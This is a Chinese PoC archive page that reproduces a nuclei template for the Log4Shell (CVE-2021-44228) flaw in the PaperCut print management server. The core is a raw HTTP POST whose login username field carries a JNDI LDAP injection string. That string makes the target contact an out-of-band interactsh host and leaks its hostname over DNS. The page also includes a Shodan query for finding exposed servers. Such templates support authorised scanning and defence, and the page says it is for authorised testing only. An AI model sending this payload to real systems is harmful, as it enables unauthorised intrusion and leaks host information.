---
title: 'papercut-log4j-rce: Papercut - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: papercut
product: Papercut
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/papercut-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/PN_zsFQv9RXqB9-QR-k4pN4kzVI_4bA1N6ig1wRP_wTeAeHWeTRWs2dVdX6VwFybpyLCWAc7zQs8HvpfJCcxdNoRc_scd2B887FTVsBPXPu4DA
references:
- https://www.papercut.com/kb/Main/Log4Shell-CVE-2021-44228/
- https://www.papercut.com/kb/Main/security-vulnerability-log/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/papercut-log4j-rce.yaml
- https://www.papercut.com/blog/print_basics/what-is-log4j-and-how-did-papercut-handle-it/
- https://kb.rbcgroup.com.au/en_AU/print-security/log4j-papercut-vulnerability
- https://www.reddit.com/r/k12sysadmin/comments/re88e4/cve202144228_papercut_is_affected/
---

# papercut-log4j-rce: Papercut - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PN_zsFQv9RXqB9-QR-k4pN4kzVI_4bA1N6ig1wRP_wTeAeHWeTRWs2dVdX6VwFybpyLCWAc7zQs8HvpfJCcxdNoRc_scd2B887FTVsBPXPu4DA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Papercut
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Papercut is susceptible to Log4j JNDI remote code execution. Papercut is a print management system.

## PoC

```yaml
id: papercut-log4j-rce

info:
  name: Papercut - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Papercut is susceptible to Log4j JNDI remote code execution. Papercut is a print management system.
  reference:
    - https://www.papercut.com/kb/Main/Log4Shell-CVE-2021-44228#product-status
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:papercut:papercut_mf:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"Papercut"
    product: papercut_mf
    vendor: papercut
  tags: cve,cve2021,rce,jndi,log4j,papercut,oast,kev,intrusive,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /app HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/app
        Content-Type: application/x-www-form-urlencoded

        service=direct%2F1%2FHome%2F%24Form&sp=S0&Form0=%24Hidden%240%2C%24Hidden%241%2CinputUsername%2CinputPassword%2C%24Submit%240%2C%24PropertySelection&%24Hidden%240=true&%24Hidden%241=X&inputUsername=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&inputPassword=a&%24Submit%240=Log+in&%24PropertySelection=en

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022072bdd2c9b218af8f0dd8e272989d49367d48994c898ba648588cc99fca8f392d022100a3412581e4798e1322ed746c1a15081fab375d5c9196dabf296265549701b63f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_papercut-log4j-rce-papercut-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_papercut-log4j-rce-papercut-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://www.papercut.com/kb/Main/Log4Shell-CVE-2021-44228/
- https://www.papercut.com/kb/Main/security-vulnerability-log/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/papercut-log4j-rce.yaml
- https://www.papercut.com/blog/print_basics/what-is-log4j-and-how-did-papercut-handle-it/
- https://kb.rbcgroup.com.au/en_AU/print-security/log4j-papercut-vulnerability
- https://www.reddit.com/r/k12sysadmin/comments/re88e4/cve202144228_papercut_is_affected/
